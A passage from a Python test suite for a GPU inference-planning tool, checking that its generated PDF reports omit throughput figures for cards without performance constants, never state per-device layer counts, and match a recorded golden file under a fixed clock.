        "aggregate ceiling": re.compile(r"aggregate ceiling", re.I),
        "decode throughput": re.compile(r"decode throughput", re.I),
        "the throughput and TTFT figures": re.compile(r"throughput and TTFT figures"),
        "bandwidth-bound estimate": re.compile(r"bandwidth-bound estimate"),
        "FP8 tensor cores": re.compile(r"FP8 tensor cores"),
        "the Basis row": re.compile(r"^Basis$"),
    }
    ts = re.compile(r"Generated \w+ \d+, \d{4} at \d{2}:\d{2}")
    heard = set()
    kept = 0

    def split(strings):
        head = next(i for i, t in enumerate(strings) if t in ("Throughput estimate", "Throughput"))
        cost, notes = strings.index("Cost estimate"), strings.index("Notes and assumptions")
        return ([ts.sub("Generated <ts>", t) for t in strings[:head]],
                strings[head:cost], strings[cost:notes], strings[notes:])

    accounted = 0
    shortened = set()
    for label, kcfg, ucfg, known, moved, unknown in absent_views():
        assert any(figure.search(t) for t in known), (
            f"{label}: the report with constants prints no figure, so this sees nothing")
        leaked = [t for t in unknown if figure.search(t)]
        assert not leaked, f"{label}: the report without constants prints {leaked[:3]!r}"
        k_head, k_tp, k_cost, _ = split(known)
        u_head, u_tp, u_cost, _ = split(unknown)
        reasons = [t for t in unknown if all(r.search(t) for r in why)]
        assert len(reasons) == 1 and reasons[0] in u_tp, (
            f"{label}: the reason should appear once, in the throughput section; found {reasons!r}")
        assert "Not modelled" in u_tp, f"{label}: the throughput table does not say 'Not modelled': {u_tp!r}"
        # The batch row is KV arithmetic and stands in both.
        row = "Max batch at this context"
        assert row in u_tp and u_tp[u_tp.index(row) + 1] == k_tp[k_tp.index(row) + 1], (
            f"{label}: the max-batch row did not survive unchanged")
        assert u_head == k_head, f"{label}: the report before the throughput section depends on the constants"
        assert u_cost == k_cost, f"{label}: the cost section or the command depends on the constants"
        # No number in the throughput section but the max-batch row's, once the
        # card's own name is out: a figure cannot come back under any unit, in a
        # row of its own or inside the reason.
        name = ucfg["gpu"]["name"]
        value = u_tp[u_tp.index(row) + 1]
        rest = [t for t in u_tp if t not in (row, value)]
        shown = [n for t in rest for n in NUMBER.findall(t.replace(name, " "))]
        assert not shown, (
            f"{label}: the throughput section shows {shown} for a card without constants: {rest!r}")
        # The notes keep every sentence that is not about speed, word for word and
        # in order, and show only numbers they showed with constants, in the same
        # order — the rule the page is held to in tests/model.test.js.
        k_notes, u_notes = split(known)[3], split(unknown)[3]

        def sentences(strings):
            return [x for t in strings for x in re.split(r"(?<=[.!?])\s+", t.replace(name, " ")) if x]

        before, after = sentences(k_notes), " ".join(sentences(u_notes))
        at = 0
        for sentence in before:
            if any(rx.search(sentence) for rx in speech.values()):
                continue
            found = after.find(sentence, at)
            assert found >= 0, f"{label}: the notes lost {sentence!r} when the constants went"
            at = found + len(sentence)
            kept += 1
        numbers, may = NUMBER.findall(after), NUMBER.findall(" ".join(before))
        assert in_order_within(numbers, may), (
            f"{label}: the notes show numbers without constants they did not show with them: "
            f"{numbers} against {may}")
        # Nothing new, the reverse of the rule above and the one that does not
        # depend on recognising a unit. Every sentence the report without
        # constants shows — in a table cell, a paragraph, a bullet, the footer,
        # or anything printed while the document was built — must be a sentence
        # the report with constants shows outside the strings that carry a
        # figure, a shortening of one of its speed sentences, or one of the
        # reason strings above. A figure under a unit nobody listed, a number
        # spelled as a word and a claim about speed with no number in it are all
        # the same failure here: text that was not there before.
        assert len(moved) == len(known), (
            f"{label}: moving the throughput figures changed how the report is laid out")
        still = [known[i] for i in range(len(known))
                 if known[i] == moved[i] and not figure.search(known[i])]
        outside, spoken = set(), []
        for raw in still:
            for t in texts_of(raw, name):
                outside.add(t)
                if any(rx.search(t) for rx in speech.values()):
                    spoken.append(t)
        for raw in unknown:
            for t in texts_of(raw, name):
                accounted += 1
                is_shortening = t in SHORTENED and any(
                    in_order_within(words_of(t), words_of(said)) for said in spoken)
                if is_shortening:
                    shortened.add(t)
                assert t in outside or t in REASON or is_shortening, (
                    f"{label}: the report without constants shows text the report with them does not "
                    f"show outside its figures, and that is neither a reason string nor a listed "
                    f"shortening: {t!r}")
        for heard_name, rx in speech.items():
            heard.update([heard_name] if any(rx.search(t) for t in known) else [])
            said = [t for t in unknown if rx.search(t)]
            assert not said, (
                f"{label}: without constants the report still mentions {heard_name}: {said[0][:160]!r}")
    # Every pattern has to have matched a report with constants, or it guards nothing.
    assert heard == set(speech), f"never seen with constants, so not guarding: {sorted(set(speech) - heard)}"
    assert kept > 50, f"only {kept} note sentences were checked for survival"
    assert sorted(shortened) == sorted(SHORTENED), (
        "a listed shortening is never emitted where the sentence it shortens stood, so it "
        f"excuses nothing: {sorted(set(SHORTENED) - shortened)}")
    assert accounted > 1000, f"only {accounted} texts were accounted for"

test("the report prints no throughput figure without constants, and says why in its place",
     check_the_report_says_why_where_the_figures_were)


def check_the_report_prints_no_none_without_constants():
    bad = re.compile(r"\bNone\b|\bnan\b|\bNaN\b|\binf\b|N/A|" + FIGURE.pattern, re.I)
    for sample in ("~None ms", "nan tokens/sec", "~0 tokens/sec", "N/A", "inf", "~0 ms",
                   "~0 tokens per second", "~0 milliseconds", "~0 t/s", "0 tps",
                   "Expect roughly 0 tokens per second per user."):
        assert bad.search(sample), f"the pattern cannot see {sample!r}"
    chars = known_hits = 0
    for label, kcfg, ucfg, known, moved, unknown in absent_views():
        for t in unknown:
            m = bad.search(t)
            assert not m, f"{label}: the report without constants prints {m.group(0)!r} in {t[:160]!r}"
            chars += len(t)
        known_hits += sum(bool(bad.search(t)) for t in known)
    assert known_hits and chars > 20000, (
        f"not discriminating: {known_hits} strings matched with constants, {chars} characters scanned")

test("the report prints no None, nan or throughput figure for a card without constants",
     check_the_report_prints_no_none_without_constants)


def check_a_card_without_constants_gets_a_real_pdf():
    """Through a real cfg builder and a real reportlab build, not the story spy:
    the layout has to hold the replacement rows."""
    key = "__no_constants_probe"
    gr.GPUS[key] = dict(gr.GPUS["h100-80"], name="Unmeasured 80 GB", vendor="acme",
                        perfKey="acme-unmeasured")
    fd, out = tempfile.mkstemp(suffix=".pdf")
    os.close(fd)
    try:
        with contextlib.redirect_stdout(io.StringIO()):
            cfg = gr.from_cli_args(dict_args(cli_args_for("llama31-8b"), gpu=key, ngpu=2))
        assert gr.compute(cfg)["throughput_modelled"] is False, "the probe card was given constants"
        gr.ReportCard(cfg, output_path=out).generate()
        with open(out, "rb") as f:
            head = f.read(5)
        assert head == b"%PDF-" and os.path.getsize(out) > 1000, (
            f"no PDF was written: {head!r}, {os.path.getsize(out)} bytes")
    finally:
        del gr.GPUS[key]
        os.remove(out)

test("a card without constants goes through the CLI builder to a real PDF",
     check_a_card_without_constants_gets_a_real_pdf)


# ---- what today's cards put in the PDF -------------------------------------
# The same hole tests/model.test.js closes for the page, on this side. Every
# display check above is differential: the report with constants against the
# same report without, held to the throughput figures. It catches a sentence
# added to one of them and is blind to a sentence added to both — a note
# appended for every card in the catalog reads identically on both sides, so
# the comparison has nothing to notice.
#
# That is not hypothetical here: appending one line to the notes, for every
# card, unconditionally, passes the whole suite.
#
# So this records what generate() actually emits today. story_strings() is the
# spy the absent-constants checks use — the story, KeepTogether's children,
# bullets, table cells, drawings, the header and footer callbacks, the document
# metadata, and anything printed to either stream while the document was built.
# If a reader can end up seeing it, it is in here.
#
# Deliberate change?  UPDATE_GOLDEN=1 python3 tests/report.test.py
# then read the diff before committing it.
print("\nWhat today's cards put in the PDF")

GOLDEN_REPORT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "golden", "report.json")

# Two clocks run through the document: the cover's "Generated <date> at <time>"
# and the footer's own date. Both read HELD, and both are replaced —
# and the replacement keeps the shape, so a document that stops dating itself
# still fails.
#
# The footer's used to be matched as today's literal date value (\b<today>\b)
# rather than by where it sits — which caught the footer, but a \b word
# boundary is satisfied just as well by a date sitting inside a longer
# sentence, and a recorded price carries the date it was read
# (fix/cost-provenance) *as* a sentence: "...read 2026-09-22. Specialized...".
# The day this ran was also the day every price on the catalog was read, so
# every one of those embedded dates got blanked into the golden too — and
# every day after, today's clock no longer equals that recorded date, so the
# blanking stops firing and the golden and a fresh run permanently disagree.
# \A...\Z instead of \b...\b: the footer's date is drawn as nothing but that
# date (see the drawRightString call it comes from), so it is the *entire*
# captured string, never a fragment of a longer one — the one shape a
# recorded, sentence-embedded date can never take. That is what makes this
# "by context", not by value: it keys on the string's shape, not on whether
# its value happens to match today.
#
# Both placeholders use [brackets], not <angle brackets>: reader_view() strips
# anything matching <[^>]*> as reportlab markup (<b>, <br/>, ...), so an
# angle-bracket placeholder inserted *before* reader_view() runs is stripped
# right back out — "Generated <date> at <time>" golden as "Generated  at ",
# both clocks scrubbed to invisible rather than to a readable placeholder.
#
# Both scrubs key on HELD's value, not on a shape or on the machine's clock.
# The report reads HELD, so a cover or footer that reads any other clock
# lands in the golden as a difference instead of scrubbing itself clean. The
# cover's scrub was a shape until a cold check read the clock around the hold
# for FP8 reports only, and every golden case still matched.
def golden_clocks():
    return (
        (re.compile(re.escape(HELD_COVER)), "Generated [date] at [time]"),
        (re.compile(r"\A" + re.escape(HELD_DATE) + r"\Z"), "[today]"),
    )


def check_the_golden_scrubs_only_the_held_clock():
    """The scrubs hide HELD's two clocks and nothing else. A scrub that matched any
    clock would hide a report that reads the real one: every golden case would
    still match, and only the test registered last would notice."""
    def scrub(text):
        for rx, placeholder in golden_clocks():
            text = rx.sub(placeholder, text)
        return text

    held = [f"{HELD_COVER} — 1x H100 80GB", HELD_DATE]
    # A minute later is another cover but the same footer date, so the dates
    # come only from other days.
    others = ([f"Generated {when.strftime('%B %d, %Y at %H:%M')} — 1x H100 80GB"
               for when in (HELD + timedelta(minutes=1), HELD + timedelta(days=1), datetime.now())]
              + [when.strftime("%Y-%m-%d") for when in (HELD + timedelta(days=1), datetime.now())])
    assert all(scrub(t) != t for t in held), (
        f"a scrub no longer hides the held clock: {[t for t in held if scrub(t) == t]!r}")
    assert all(scrub(t) == t for t in others), (
        f"a scrub hides a clock that is not the held one: {[t for t in others if scrub(t) != t]!r}")

test("the golden's clock scrubs hide the held clock and no other",
     check_the_golden_scrubs_only_the_held_clock)


def golden_cases():
    """Every catalog row at one canonical load, then the axes that change what
    the report says rather than what it computes, then the same without
    constants — mirroring tests/model.test.js's cases so a change that shows up
    on one side can be looked for on the other."""
    dense8b = dict(gr.arch_fields(gr.PRESETS["llama31-8b"]))
    seventy = dict(gr.arch_fields(gr.PRESETS["llama31-70b"]))

    def cfg(card, boards, arch=None, **over):
        base = dict(arch or dense8b, bpp=2, ctx=8192, conc=16, n_gpu=boards, gpu=card,
                    nvlink=True, kv_bpp=2, vendor=card["vendor"], perfKey=card["perfKey"],
                    hf_model=None, model_name=None, preset="llama31-8b")
        base.update(over)
        return base

    # NVLink as every builder sets it: asked for, and granted only to a board
    # that has it (nvlink_for). Left on for every card, the MI250X — two devices
    # on one board with no NVLink — recorded a report the tool cannot produce.
    cases = [(f"{slug} — 8B bf16, 16 at 8K", cfg(gr.GPUS[slug], 1, nvlink=gr.supports_nvlink(gr.GPUS[slug])))
             for slug in sorted(gr.GPUS)]
    h, t4 = gr.GPUS["h100-80"], gr.GPUS["t4-16"]
    keyless_h, keyless_t4 = dict(h, perfKey="no-such-key"), dict(t4, perfKey="no-such-key")
    cases += [
        ("h100-80 x8 NVLink — 70B bf16", cfg(h, 8, seventy, preset="llama31-70b")),
        ("h100-80 x8 PCIe — 70B bf16, the fabric note",
         cfg(h, 8, seventy, preset="llama31-70b", nvlink=False)),
        ("h100-80 x16 PCIe — past one NVLink domain, so the heuristic caveat",
         cfg(h, 16, seventy, preset="llama31-70b", nvlink=False)),
        ("h100-80 x1 — 70B bf16 does not fit, so the verdict and the board advice",
         cfg(h, 1, seventy, preset="llama31-70b")),
        ("h100-80 x1 — fp8 weights on silicon that has the tensor cores",
         cfg(h, 1, bpp=1, quant="fp8")),
        ("t4-16 x1 — fp8 weights on silicon that does not, so the caveat",
         cfg(t4, 1, bpp=1, quant="fp8", nvlink=False)),
        ("h100-80 x1 — GGUF weights, so the plugin guidance under the command",
         cfg(h, 1, bpp=0.63, quant="gguf")),
        ("h100-80 x1 — AWQ weights", cfg(h, 1, bpp=0.5, quant="awq")),
        # The CLI as it runs with no --prec, through its own parser: every case above
        # names its precision, so the default itself was invisible here while it was AWQ.
        ("h100-80 x1 — GGUF on a preset's own repo, so a stand-in path, the base tokenizer and the line saying why",
         gr.from_cli_args(gr.build_parser().parse_args(["--preset", "llama31-8b", "--gpu", "h100-80", "--prec", "q4km"]))),
        ("(CLI defaults) a100-40 x1 — --preset gemma4-26b and nothing else",
         gr.from_cli_args(gr.build_parser().parse_args(["--preset", "gemma4-26b"]))),
        ("h100-80 x1 — 256 at 1K, so the KV queue warning", cfg(h, 1, ctx=1024, conc=256)),
        # ROCm: vLLM's own image, and the lines that apply to the plan.
        ("mi300x-192 x1 — AWQ weights, so AITER on and the AWQ lines",
         cfg(gr.GPUS["mi300x-192"], 1, bpp=0.5, quant="awq", nvlink=False)),
        ("mi210-64 x1 — FP8 weights asked for, refused: vLLM has no FP8 weight kernel for gfx90a",
         cfg(gr.GPUS["mi210-64"], 1, bpp=1, quant="fp8", nvlink=False)),
        ("mi250x-128 x2 — four GCDs on two boards", cfg(gr.GPUS["mi250x-128"], 2, nvlink=False)),
        ("rx7900xtx-24 x1 — an FP8 KV cache on RDNA3, the unverified path, 4 users so it fits",
         cfg(gr.GPUS["rx7900xtx-24"], 1, kv_bpp=1, conc=4, nvlink=False)),
        ("h100-80 x1 — a model imported by id rather than named by a preset",
         cfg(h, 1, hf_model="org/imported-8b", model_name="imported-8b", preset=None)),
        # No catalog row is keyless until the AMD rows land. What the report says
        # in place of a figure is as much "what it emits" as the figure was, and
        # the comparisons cannot pin it — it is the thing they are comparing.
        ("(no constants) h100-80 x1 — 8B bf16, the reason in place of the figures",
         cfg(keyless_h, 1)),
        ("(no constants) h100-80 x8 PCIe — 70B bf16, past one domain",
         cfg(keyless_h, 8, seventy, preset="llama31-70b", nvlink=False)),
        ("(no constants) t4-16 x1 — fp8 on silicon without the tensor cores",
         cfg(keyless_t4, 1, bpp=1, quant="fp8", nvlink=False)),
    ]
    return cases


GOLDEN_ATTR = re.compile(r'\s([a-zA-Z][\w-]*)="([^"]*)"')
GOLDEN_TAG = re.compile(r"<[^>]*>")


def reader_view(raw):
    """What a reader takes off a string, rather than the markup carrying it.

    The same rule tests/model.test.js applies to the page, for the same reason:
    reportlab's own markup (<b>, <font>, <br/>) is not shown to anyone, and
    charging a full golden update for touching it teaches people to regenerate
    without reading the diff — the one way this test can fail silently.

    Attribute values are kept and sorted, because a figure with no text hides in
    one; `class` is dropped, because no reader sees a class name."""
    text = str(raw)
    attrs = sorted(f"{name}={value}" for name, value in GOLDEN_ATTR.findall(text)
                   if name.lower() != "class")
    body = GOLDEN_TAG.sub(" ", text)
    for entity, ch in (("&nbsp;", " "), ("&lt;", "<"), ("&gt;", ">"), ("&amp;", "&")):
        body = body.replace(entity, ch)
    body = re.sub(r"\s+", " ", body).strip()
    return {"text": body, "attrs": attrs} if attrs else body


def capture_golden():
    out = {}
    for label, cfg in golden_cases():
        strings = story_strings(cfg)
        for rx, placeholder in golden_clocks():
            strings = [rx.sub(placeholder, s) for s in strings]
        out[label] = [reader_view(s) for s in strings]
    return out


# ---- no part of the PDF states a per-device layer count ----------------------
# The page's "Layers per device" tile and its per-card L<start>–<end> ranges divided
# layers by the device count: pipeline-parallel arithmetic, on a command that never
# emits --pipeline-parallel-size. Under TP × DP every device holds a slice of every
# layer. The PDF never printed the figure, and this holds it to that on the axes
# tests/model.test.js sweeps the page on, derived the same way: every row of
# data/gpus.json and the synthetic dual-GCD board, every device count from 2 to 9 and
# each power of two from 16 to the page's GPU-count slider maximum, the first dense
# and the first MoE preset, and NVLink asked for and not, granted only where the
# board has it. The rules are the page test's, so a wording one catches the other does.

def layer_split_claims(text, layers, devices):
    figures = sorted({math.ceil(layers / devices), layers // devices} - {0})
    num = lambda n: rf"(?<![\d.,])~?\s*{n}(?!\d|[.,]\d)"
    gap = r"[^\d.!?;\n]{0,30}?"
    rules = [('"layers per device" or "per GPU"', re.compile(
                 r"\blayers?\s*(?:per|/|for each|on each)\s*(?:device|gpu|gcd|card|rank)s?\b", re.I)),
             ("an L<a>–<b> range", re.compile(r"(?<!#)\bL\d+\s*[–-]\s*L?\d+\b")),
             ('a "layers <a>–<b>" range', re.compile(r"\blayers?:?\s+\d+\s*[–-]\s*\d+", re.I)),
             (f'"~N of {layers}"', re.compile(rf"~\s*\d+\s+of\s+{layers}(?!\d)"))]
    for n in figures:
        rules += [(f'{n} beside the word "layer"',
                   re.compile(rf"\blayers?\b{gap}{num(n)}(?!\s*-?\s*ways?\b)", re.I)),
                  (f'{n} before the word "layer"', re.compile(rf"{num(n)}{gap}\blayers?\b", re.I)),
                  (f"{n} of {layers}", re.compile(rf"{num(n)}\s+of\s+{layers}(?!\d)")),
                  (f"{n} per device", re.compile(
                      rf"{num(n)}\s*(?:per|/|for each|on each)\s*(?:device|gpu|gcd|card|rank)s?\b", re.I))]
    return [f"{what}: {m.group(0)!r}" for what, rx in rules for m in [rx.search(text)] if m]


def layer_split_plans():
    rows = json.load(open(os.path.join(ROOT, "data", "gpus.json")))["data"]
    cards = list(rows.items()) + [("(synthetic) dual-GCD", DUAL)]
    page = open(os.path.join(ROOT, "index.html")).read()
    top = int(re.search(r'\bmax="(\d+)"',
                        re.search(r'<input\b[^>]*\bid="gpu-count"[^>]*>', page).group(0)).group(1))
    counts = list(range(2, 10)) + [n for n in (2 ** k for k in range(4, 12)) if n <= top]
    dense = next((k, p) for k, p in gr.PRESETS.items() if not p.get("moe"))
    moe = next((k, p) for k, p in gr.PRESETS.items() if p.get("moe"))
    plans = []
    for slug, card in cards:
        for devices in counts:
            boards, rest = divmod(devices, card.get("devices", 1))
            if rest or boards > top:
                continue
            for key, preset in (dense, moe):
                for asked in (True, False):
                    if asked and not gr.supports_nvlink(card):
                        continue  # not granted, so the same plan as not asked
                    cfg = dict(gr.arch_fields(preset), bpp=2, ctx=8192, conc=16, n_gpu=boards,
                               gpu=card, nvlink=asked, kv_bpp=2, vendor=card["vendor"],
                               perfKey=card["perfKey"], hf_model=preset.get("hf", "m"),
                               model_name=preset.get("name", key))
                    plans.append((f"{slug} x{boards} ({devices} devices), {key}, "
                                  f"{'NVLink asked' if asked else 'NVLink not asked'}",
                                  slug, devices, cfg))
    return plans, cards, counts


def check_the_detector_finds_the_figures_the_page_used_to_print():
    for text, layers, devices in (("Layers per device ~10 of 80", 80, 8),
                                  ("41 GB / 80 GB (52%) · L40–79", 80, 2),
                                  ("Layer split ~6 of 48", 48, 8), ("Layers per GPU: 3", 48, 16),
                                  ("Layers/device ~4", 32, 8), ("~16 layers each", 32, 2),
                                  ("Layers 80 (~10 per device)", 80, 8)):
        assert layer_split_claims(text, layers, devices), f"the detector misses {text!r}"
    assert not layer_split_claims("the dense layers shard only 8 ways", 64, 8), (
        "a sharding degree beside 'layers' is not a layer count")


def check_no_part_of_the_pdf_states_a_per_device_layer_count():
    plans, cards, counts = layer_split_plans()
    unreached = [n for n in counts if not any(p[2] == n for p in plans)]
    assert not unreached, f"no plan has {unreached} devices"
    for slug, _ in cards:
        assert any(p[1] == slug and p[2] <= 4 for p in plans) and \
            any(p[1] == slug and p[2] >= 5 for p in plans), f"{slug} misses a device-count regime"
    found = []
    for name, _, devices, cfg in plans:
        text = "\n".join(re.sub(r"<[^>]*>", " ", re.sub(r"<br\s*/?>|</?para[^>]*>", "\n", s))
                         for s in story_strings(cfg))
        text = text.replace("&amp;", "&").replace("&lt;", "<").replace("&gt;", ">").replace("&nbsp;", " ")
        assert "Layers" in text, f"{name}: the story was not read (its model table is missing)"
        found += [f"{name}: {c}" for c in layer_split_claims(text, cfg["layers"], devices)]
    assert not found, (f"{len(found)} place(s) in the PDF state a per-device layer count:\n  "
                       + "\n  ".join(found[:6]))


test("the per-device layer detector finds the figures the page used to print",
     check_the_detector_finds_the_figures_the_page_used_to_print)
test("no part of the PDF states a per-device layer count, on any card, count, model or link",
     check_no_part_of_the_pdf_states_a_per_device_layer_count)


def check_the_report_still_says_what_the_golden_records():
    now = capture_golden()
    if os.environ.get("UPDATE_GOLDEN"):
        os.makedirs(os.path.dirname(GOLDEN_REPORT), exist_ok=True)
        with open(GOLDEN_REPORT, "w", encoding="utf-8") as fh:
            json.dump(now, fh, indent=1, ensure_ascii=False, sort_keys=True)
            fh.write("\n")
        print(f"       (rewrote {GOLDEN_REPORT} — read the diff)")
        return
    assert os.path.exists(GOLDEN_REPORT), (
        f"{GOLDEN_REPORT} is missing — UPDATE_GOLDEN=1 python3 tests/report.test.py writes it")
    with open(GOLDEN_REPORT, encoding="utf-8") as fh:
        golden = json.load(fh)

    # What moved, not that something did: a golden whose failure says only "not
    # equal" is a golden nobody updates honestly.
    moved = []
    for label in sorted(set(golden) | set(now)):
        was, has = golden.get(label), now.get(label)
        if was == has:
            continue
        if was is None or has is None:
            moved.append((label, "(case absent)" if was is None else "(case removed)", ""))
            continue
        for i in range(max(len(was), len(has))):
            a = was[i] if i < len(was) else None
            b = has[i] if i < len(has) else None
            if a != b:
                moved.append((f"{label} / string {i}",
                              "(absent)" if a is None else a, "(absent)" if b is None else b))
    if not moved:
        return
    shown = "\n".join(f"  {at}\n    was: {str(a)[:220]!r}\n    now: {str(b)[:220]!r}"
                      for at, a, b in moved[:6])
    raise AssertionError(
        f"{len(moved)} recorded string(s) changed. If every one of these was meant, "
        f"UPDATE_GOLDEN=1 python3 tests/report.test.py and commit the diff.\n{shown}"
        + (f"\n  ... and {len(moved) - 6} more" if len(moved) > 6 else ""))


def check_the_golden_records_the_shapes_that_matter():
    """The case list is a literal, and every literal in this file that decides
    coverage is checked against what the tool ships. Derived from the cases, so
    a case dropped from the list fails here rather than silently narrowing the
    golden the next time someone regenerates it."""
    cases = golden_cases()
    cfgs = [cfg for _, cfg in cases]
    named = [label for label, _ in cases]
    missing = [slug for slug in gr.GPUS if not any(n.startswith(slug + " ") for n in named)]
    assert not missing, f"the golden stopped recording catalog rows: {missing}"
    # Every case is a report the tool can produce: NVLink only on a board that has it.
    unreachable = [label for label, c in cases if c.get("nvlink") and not gr.supports_nvlink(c["gpu"])]
    assert not unreachable, f"the golden records NVLink on a board without it: {unreachable}"

    def comp(cfg):
        return gr.compute(cfg)

    shapes = {
        "an OAM board with more than one device": lambda cs: any(
            c["gpu"].get("form") == "oam" and gr.device_count_for(c) > 1 for c in cs),
        "a price tier with no confirmed price": lambda cs: any(
            c["gpu"].get(t) is None for c in cs for t in ("hyper", "spec", "spot")),
        "a price recorded by hand": lambda cs: any(c["gpu"].get("priceRecord") for c in cs),
        "a card with constants": lambda cs: any(comp(c)["throughput_modelled"] for c in cs),
        "a card with none": lambda cs: any(not comp(c)["throughput_modelled"] for c in cs),
        "one board": lambda cs: any(c["n_gpu"] == 1 for c in cs),
        "past one NVLink domain": lambda cs: any(gr.device_count_for(c) > 8 for c in cs),
        "PCIe": lambda cs: any(not c.get("nvlink") for c in cs),
        "a model that does not fit": lambda cs: any(not comp(c)["fits"] for c in cs),
        "fp8 weights on silicon with the tensor cores":
            lambda cs: any(c.get("quant") == "fp8" and c["gpu"]["caps"]["fp8"] for c in cs),
        "fp8 weights on silicon without them":
            lambda cs: any(c.get("quant") == "fp8" and not c["gpu"]["caps"]["fp8"] for c in cs),
        "a batch the KV cache cannot hold":
            lambda cs: any(comp(c)["batch_limited"] for c in cs),
        "a model imported by id": lambda cs: any(c.get("hf_model") for c in cs),
        # The one quantization the report prints guidance for under the command,
        # as the page golden records it under its command panel.
        "GGUF weights": lambda cs: any(c.get("quant") == "gguf" and comp(c)["fits"] for c in cs),
        "AWQ weights": lambda cs: any(c.get("quant") == "awq" for c in cs),
        "a stand-in for a pre-quantized checkpoint": lambda cs: any(
            c.get("model_from_preset") and c.get("quant") in ("awq", "gptq", "gguf") for c in cs),
        "the CLI as it runs with no --prec": lambda cs: any(c.get("model_name") == gr.PRESETS["gemma4-26b"]["name"]
                                                            and c["bpp"] == 1 for c in cs),
        "a ROCm command with AITER on": lambda cs: any(c["gpu"].get("gfx") == "gfx942" for c in cs),
        "FP8 weights refused on a card vLLM has no FP8 kernel for":
            lambda cs: any(c.get("quant") == "fp8" and c["gpu"]["vendor"] == "amd" and c["gpu"].get("gfx") != "gfx942"
                           for c in cs),
        "a ROCm command on more than one dual-GCD board":
            lambda cs: any(c["gpu"]["vendor"] == "amd" and c["gpu"]["devices"] > 1 and c["n_gpu"] > 1 for c in cs),
        # Printed only under a command, so only a plan that fits records it.
        "an FP8 KV cache on RDNA3": lambda cs: any(c["gpu"].get("gfx") == "gfx1100" and c["kv_bpp"] < 2
                                                   and comp(c)["fits"] for c in cs),
    }
    gone = [name for name, hits in shapes.items() if not hits(cfgs)]
    assert not gone, "the golden no longer records: " + ", ".join(gone)


test("the golden records every catalog row, and the shapes that change what the report says",
     check_the_golden_records_the_shapes_that_matter)


test("the report still says exactly what the golden records",
     check_the_report_still_says_what_the_golden_records)


def check_every_report_built_here_read_the_held_clock():
    """Every report this suite built printed HELD, on its cover and on every page:
    every golden case, every absent-constants pair, every packaging probe, however
    the suite read it (story_strings(), report_text() or a real PDF). The record
    is kept in the report's own classes, so a helper added later is covered too.
    A clock read that goes around the hold fails here the day it lands, on
    whichever config it is gated on, as long as some check builds that config.
    Registered last, so it sees every build.

    HELD must also sit far from any real clock. A hold taken at the real time
    keeps a run consistent, but a clock read around it prints the same minute
    and passes."""
    real = datetime.now()
    assert abs((real - HELD).days) > 365, (
        f"HELD is {HELD}, within a year of the real clock ({real:%Y-%m-%d}), so a report that "
        f"reads the real clock prints what the held one would")
    wrong = [c for c in COVERS if c != {HELD_COVER}]
    assert not wrong, (
        f"{len(wrong)} of {len(COVERS)} reports did not print exactly the held cover clock "
        f"{HELD_COVER!r}; the first printed {sorted(wrong[0])!r}")
    wrong_dates = [d for d in PAGE_DATES if d != [HELD_DATE]]
    assert not wrong_dates, (
        f"{len(wrong_dates)} of {len(PAGE_DATES)} pages did not draw exactly the held date "
        f"{HELD_DATE!r}; the first drew {wrong_dates[0]!r}")
    assert len(COVERS) >= len(golden_cases()) and PAGE_DATES, (
        f"only {len(COVERS)} reports and {len(PAGE_DATES)} pages were recorded, fewer than the "
        f"golden's {len(golden_cases())} cases, so this saw too little")

test("every report this suite built printed the held clock, so no check depends on when it runs",
     check_every_report_built_here_read_the_held_clock)


print(f"\n{pass_ct} passed, {fail_ct} failed\n")
sys.exit(1 if fail_ct else 0)
